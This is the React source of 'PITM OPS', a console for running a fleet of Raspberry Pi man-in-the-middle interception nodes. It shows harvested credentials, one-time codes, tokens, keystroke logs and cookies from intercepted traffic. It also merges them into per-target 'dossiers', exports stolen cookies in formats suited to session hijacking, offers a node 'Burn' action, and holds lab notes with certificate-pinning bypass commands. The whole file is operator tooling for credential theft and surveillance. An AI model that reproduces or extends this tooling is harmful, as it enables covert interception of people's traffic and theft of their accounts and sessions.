import { useCallback, useEffect, useMemo, useState } from "react";
import {
  api,
  loadConfig,
  saveConfig,
  fmtTs,
  copyText,
  cookiesToNetscape,
} from "./api.js";

const VIEWS = [
  { id: "dashboard", label: "Dashboard" },
  { id: "pis", label: "Fleet" },
  { id: "data", label: "Telemetry" },
  { id: "dossier", label: "Dossier" },
  { id: "stats", label: "Stats" },
  { id: "notes", label: "Lab notes" },
  { id: "settings", label: "Settings" },
];

function Toast({ msg }) {
  if (!msg) return null;
  return <div className="toast show">{msg}</div>;
}

function StatusDot({ on }) {
  return <span className={`dot ${on ? "on" : ""}`} />;
}

export default function App() {
  const [view, setView] = useState("dashboard");
  const [toast, setToast] = useState("");
  const [cfg, setCfg] = useState(loadConfig());
  const cfgOk = !!(cfg.workerUrl && cfg.apiKey);

  const [pis, setPis] = useState([]);
  const [rows, setRows] = useState([]);
  const [stats, setStats] = useState([]);
  const [dossier, setDossier] = useState(null);
  const [dossierTid, setDossierTid] = useState("");
  const [lastSync, setLastSync] = useState(null);
  const [syncing, setSyncing] = useState(false);
  const [auto, setAuto] = useState(true);
  const [filters, setFilters] = useState({
    site: "",
    pi: "",
    tid: "",
    type: "",
    q: "",
    min_priority: "",
  });

  const flash = (m) => {
    setToast(m);
    setTimeout(() => setToast(""), 2000);
  };

  const onlineCount = useMemo(() => pis.filter((p) => p.online).length, [pis]);

  const loadPis = useCallback(async () => {
    if (!cfgOk) return;
    const data = await api.pis();
    setPis(data || []);
  }, [cfgOk]);

  const loadStats = useCallback(async () => {
    if (!cfgOk) return;
    setStats((await api.stats()) || []);
  }, [cfgOk]);

  const runQuery = useCallback(
    async (extra = {}) => {
      if (!cfgOk) return;
      const params = { limit: 300, ...filters, ...extra };
      Object.keys(params).forEach((k) => {
        if (!params[k]) delete params[k];
      });
      setRows((await api.query(params)) || []);
    },
    [cfgOk, filters]
  );

  const syncAll = useCallback(async () => {
    if (!cfgOk) return;
    setSyncing(true);
    try {
      await Promise.all([
        loadPis(),
        loadStats(),
        view === "data" || view === "dashboard" ? runQuery() : Promise.resolve(),
      ]);
      setLastSync(new Date());
    } catch (e) {
      flash(e.message || String(e));
    } finally {
      setSyncing(false);
    }
  }, [cfgOk, loadPis, loadStats, runQuery, view]);

  // Auto-refresh every 8s when enabled
  useEffect(() => {
    if (!cfgOk || !auto) return;
    syncAll();
    const t = setInterval(syncAll, 8000);
    return () => clearInterval(t);
  }, [cfgOk, auto, syncAll]);

  async function openDossier(tid) {
    const id = (tid || dossierTid || filters.tid || "").trim();
    if (!id) return flash("tid required");
    try {
      setDossier(await api.dossier(id));
      setDossierTid(id);
      setView("dossier");
    } catch (e) {
      flash(e.message);
    }
  }

  async function doBurn(hostname) {
    if (!confirm(`Request burn for ${hostname}?`)) return;
    try {
      const r = await api.burn(hostname);
      await copyText(r.ssh_cmd || "");
      flash("Burn recorded — SSH command copied");
      syncAll();
    } catch (e) {
      flash(e.message);
    }
  }

  function saveSettings() {
    saveConfig(cfg);
    flash("Configuration saved");
    setTimeout(() => syncAll(), 100);
  }

  return (
    <div id="app">
      <aside className="sidebar">
        <div className="brand">
          PITM <span>OPS</span>
        </div>
        <div className="side-status">
          <StatusDot on={cfgOk && onlineCount > 0} />
          <span>
            {cfgOk ? `${onlineCount} node${onlineCount === 1 ? "" : "s"} online` : "not configured"}
          </span>
        </div>
        {VIEWS.map((v) => (
          <button
            key={v.id}
            className={`nav-btn ${view === v.id ? "active" : ""}`}
            onClick={() => setView(v.id)}
          >
            {v.label}
          </button>
        ))}
        <div className="side-foot">
          <label className="toggle">
            <input
              type="checkbox"
              checked={auto}
              onChange={(e) => setAuto(e.target.checked)}
            />
            Auto-sync 8s
          </label>
          <div className="meta">
            {syncing ? "syncing…" : lastSync ? `synced ${lastSync.toLocaleTimeString()}` : "idle"}
          </div>
        </div>
      </aside>

      <section className="main">
        <header className="topbar">
          <div>
            <h1>{VIEWS.find((v) => v.id === view)?.label}</h1>
            <p className="sub">
              Transparent MITM fleet console · Worker-backed telemetry
            </p>
          </div>
          <div className="top-actions">
            <span className={`pill ${onlineCount ? "live" : ""}`}>
              {cfgOk ? `${onlineCount}/${pis.length} online` : "setup required"}
            </span>
          </div>
        </header>

        <div className="content">
          {!cfgOk && view !== "settings" && (
            <div className="banner">
              Configure Worker URL and API key in{" "}
              <button className="linkish" onClick={() => setView("settings")}>
                Settings
              </button>{" "}
              to start syncing.
            </div>
          )}

          {view === "dashboard" && (
            <div className="dash">
              <div className="kpi-row">
                <div className="kpi">
                  <div className="kpi-label">Online</div>
                  <div className="kpi-value">{onlineCount}</div>
                </div>
                <div className="kpi">
                  <div className="kpi-label">Known nodes</div>
                  <div className="kpi-value">{pis.length}</div>
                </div>
                <div className="kpi">
                  <div className="kpi-label">Telemetry rows</div>
                  <div className="kpi-value">{rows.length}</div>
                </div>
                <div className="kpi">
                  <div className="kpi-label">Stat groups</div>
                  <div className="kpi-value">{stats.length}</div>
                </div>
              </div>
              <h3 className="section-title">Fleet snapshot</h3>
              <div className="cards compact">
                {pis.slice(0, 8).map((p) => (
                  <div className="card" key={p.hostname}>
                    <h3>
                      <StatusDot on={p.online} />
                      {p.hostname}
                    </h3>
                    <div className="meta">
                      {p.tailscale_ip || "no tailscale"} · {fmtTs(p.last_seen)}
                    </div>
                  </div>
                ))}
                {!pis.length && <div className="empty">No nodes yet</div>}
              </div>
              <h3 className="section-title">Recent high-signal events</h3>
              <table className="data">
                <thead>
                  <tr>
                    <th>time</th>
                    <th>type</th>
                    <th>site</th>
                    <th>pi</th>
                    <th>data</th>
                  </tr>
                </thead>
                <tbody>
                  {rows
                    .filter((r) =>
                      ["creds", "otp", "tokens", "overlay_creds", "field"].includes(r.type)
                    )
                    .slice(0, 15)
                    .map((r) => (
                      <tr key={r.id || `${r.ts}-${r.type}-${r.tid}`}>
                        <td className="mono">{fmtTs(r.ts)}</td>
                        <td>
                          <span className={`badge ${r.type}`}>{r.type}</span>
                        </td>
                        <td>{r.site}</td>
                        <td className="mono">{r.pi}</td>
                        <td className="mono clamp">
                          {typeof r.data === "string" ? r.data : JSON.stringify(r.data)}
                        </td>
                      </tr>
                    ))}
                </tbody>
              </table>
            </div>
          )}

          {view === "pis" && (
            <div className="cards">
              {!pis.length && <div className="empty">No nodes have checked in.</div>}
              {pis.map((p) => {
                const ssh =
                  p.ssh ||
                  (p.tailscale_ip
                    ? `ssh pitm@${p.tailscale_ip}`
                    : `ssh pitm@${p.hostname}`);
                return (
                  <div className="card" key={p.hostname}>
                    <h3>
                      <StatusDot on={p.online} />
                      {p.hostname}
                      <span className={`tag ${p.online ? "ok" : ""}`}>
                        {p.online ? "ONLINE" : "offline"}
                      </span>
                    </h3>
                    <div className="meta grid-meta">
                      <span>last_seen</span>
                      <span>{fmtTs(p.last_seen)}</span>
                      <span>tailscale</span>
                      <span>{p.tailscale_ip || "—"}</span>
                      <span>public</span>
                      <span>{p.public_ip || "—"}</span>
                      <span>ssh</span>
                      <span className="mono">{ssh}</span>
                    </div>
                    <div className="actions">
                      <button
                        className="btn primary"
                        onClick={async () => {
                          await copyText(ssh);
                          flash("SSH copied");
                        }}
                      >
                        Copy SSH
                      </button>
                      <button
                        className="btn"
                        onClick={() => {
                          setFilters((f) => ({ ...f, pi: p.hostname }));
                          setView("data");
                        }}
                      >
                        Telemetry
                      </button>
                      <button className="btn danger" onClick={() => doBurn(p.hostname)}>
                        Burn
                      </button>
                    </div>
                  </div>
                );
              })}
            </div>
          )}

          {view === "data" && (
            <>
              <div className="toolbar">
                <input
                  placeholder="site"
                  value={filters.site}
                  onChange={(e) => setFilters({ ...filters, site: e.target.value })}
                />
                <input
                  placeholder="pi id"
                  value={filters.pi}
                  onChange={(e) => setFilters({ ...filters, pi: e.target.value })}
                />
                <input
                  placeholder="tid"
                  value={filters.tid}
                  onChange={(e) => setFilters({ ...filters, tid: e.target.value })}
                />
                <select
                  value={filters.type}
                  onChange={(e) => setFilters({ ...filters, type: e.target.value })}
                >
                  <option value="">all types</option>
                  <option>keys</option>
                  <option>creds</option>
                  <option>field</option>
                  <option>otp</option>
                  <option>cookies</option>
                  <option>storage</option>
                  <option>tokens</option>
                  <option>overlay_creds</option>
                  <option>beacon</option>
                </select>
                <select
                  value={filters.min_priority}
                  onChange={(e) =>
                    setFilters({ ...filters, min_priority: e.target.value })
                  }
                >
                  <option value="">any priority</option>
                  <option value="40">≥ 40</option>
                  <option value="60">≥ 60</option>
                  <option value="80">≥ 80</option>
                </select>
                <input
                  placeholder="search…"
                  value={filters.q}
                  onChange={(e) => setFilters({ ...filters, q: e.target.value })}
                />
                <button className="btn primary" onClick={() => runQuery()}>
                  Apply filters
                </button>
                <button
                  className="btn"
                  onClick={async () => {
                    const jar = rows
                      .filter((r) => r.type === "cookies")
                      .map((r) => {
                        try {
                          return typeof r.data === "string" ? JSON.parse(r.data) : r.data;
                        } catch {
                          return r.data;
                        }
                      });
                    await copyText(JSON.stringify(jar, null, 2));
                    flash("Cookie JSON copied");
                  }}
                >
                  Cookies JSON
                </button>
                <button
                  className="btn"
                  onClick={async () => {
                    let out = "";
                    for (const r of rows.filter((x) => x.type === "cookies")) {
                      let d = r.data;
                      try {
                        d = typeof d === "string" ? JSON.parse(d) : d;
                      } catch {
                        /* */
                      }
                      out += cookiesToNetscape((d && d.cookie) || "", r.site || "") + "\n";
                    }
                    await copyText(out);
                    flash("Netscape cookies copied");
                  }}
                >
                  Netscape
                </button>
                <button className="btn" onClick={() => openDossier(filters.tid)}>
                  Open dossier
                </button>
              </div>
              {!rows.length ? (
                <div className="empty">No rows for current filters (auto-sync active)</div>
              ) : (
                <table className="data">
                  <thead>
                    <tr>
                      <th>time</th>
                      <th>type</th>
                      <th>site</th>
                      <th>pi</th>
                      <th>tid</th>
                      <th>ip</th>
                      <th>data</th>
                    </tr>
                  </thead>
                  <tbody>
                    {rows.map((r) => (
                      <tr key={r.id || `${r.ts}-${r.type}-${r.tid}-${r.site}`}>
                        <td className="mono">{fmtTs(r.ts)}</td>
                        <td>
                          <span className={`badge ${r.type}`}>{r.type}</span>
                        </td>
                        <td>
                          {r.site}
                          <div className="meta">{r.path}</div>
                        </td>
                        <td className="mono">{r.pi}</td>
                        <td className="mono">
                          <button
                            className="linkish"
                            onClick={() => openDossier(r.tid)}
                            title="Open dossier"
                          >
                            {r.tid}
                          </button>
                        </td>
                        <td className="mono">{r.ip}</td>
                        <td className="mono clamp">
                          {typeof r.data === "string" ? r.data : JSON.stringify(r.data)}
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              )}
            </>
          )}

          {view === "dossier" && (
            <div>
              <div className="toolbar">
                <input
                  placeholder="target tid"
                  value={dossierTid}
                  onChange={(e) => setDossierTid(e.target.value)}
                />
                <button className="btn primary" onClick={() => openDossier()}>
                  Load dossier
                </button>
              </div>
              {!dossier ? (
                <div className="empty">Enter a tid to build a merged target profile</div>
              ) : (
                <div className="card dossier">
                  <h3>Target {dossier.tid}</h3>
                  <div className="meta">sites: {(dossier.sites || []).join(", ") || "—"}</div>
                  <div className="dossier-grid">
                    <div>
                      <h4>Credentials / fields</h4>
                      <pre className="mono">{JSON.stringify(dossier.creds, null, 2)}</pre>
                    </div>
                    <div>
                      <h4>Cookies</h4>
                      <pre className="mono">{JSON.stringify(dossier.cookies, null, 2)}</pre>
                    </div>
                    <div>
                      <h4>Key logs</h4>
                      <pre className="mono">{JSON.stringify(dossier.keys, null, 2)}</pre>
                    </div>
                  </div>
                </div>
              )}
            </div>
          )}

          {view === "stats" && (
            <table className="data">
              <thead>
                <tr>
                  <th>type</th>
                  <th>site</th>
                  <th>pi</th>
                  <th>count</th>
                  <th>max pri</th>
                </tr>
              </thead>
              <tbody>
                {(stats || []).map((r, i) => (
                  <tr key={i}>
                    <td>{r.type}</td>
                    <td>{r.site}</td>
                    <td className="mono">{r.pi}</td>
                    <td>{r.c}</td>
                    <td>{r.max_pri}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          )}

          {view === "notes" && (
            <div className="card" style={{ maxWidth: 720 }}>
              <h3>Certificate pinning (lab)</h3>
              <pre className="mono" style={{ whiteSpace: "pre-wrap" }}>
{`Android (rooted/emulator):
  objection -g <package> explore
  android sslpinning disable

Frida TrustManagerImpl bypass — lab only.
iOS: jailbreak + SSL Kill Switch / Frida nsspinningbypass.

Browser traffic after CA install is the reliable path.
Pinned native apps need device control.`}
              </pre>
            </div>
          )}

          {view === "settings" && (
            <div className="settings card" style={{ maxWidth: 640 }}>
              <label>Worker URL</label>
              <input
                value={cfg.workerUrl || ""}
                onChange={(e) => setCfg({ ...cfg, workerUrl: e.target.value })}
                placeholder="https://pitm-api.xxx.workers.dev"
              />
              <label>API key</label>
              <input
                value={cfg.apiKey || ""}
                onChange={(e) => setCfg({ ...cfg, apiKey: e.target.value })}
                placeholder="same as wrangler secret API_KEY"
              />
              <div style={{ marginTop: 16 }}>
                <button className="btn primary" onClick={saveSettings}>
                  Save configuration
                </button>
              </div>
              <p className="meta" style={{ marginTop: 16 }}>
                Install as PWA from the browser menu. Config stays in localStorage on this
                device. Default Pi SSH user: <span className="mono">pitm</span>
              </p>
            </div>
          )}
        </div>
      </section>
      <Toast msg={toast} />
    </div>
  );
}
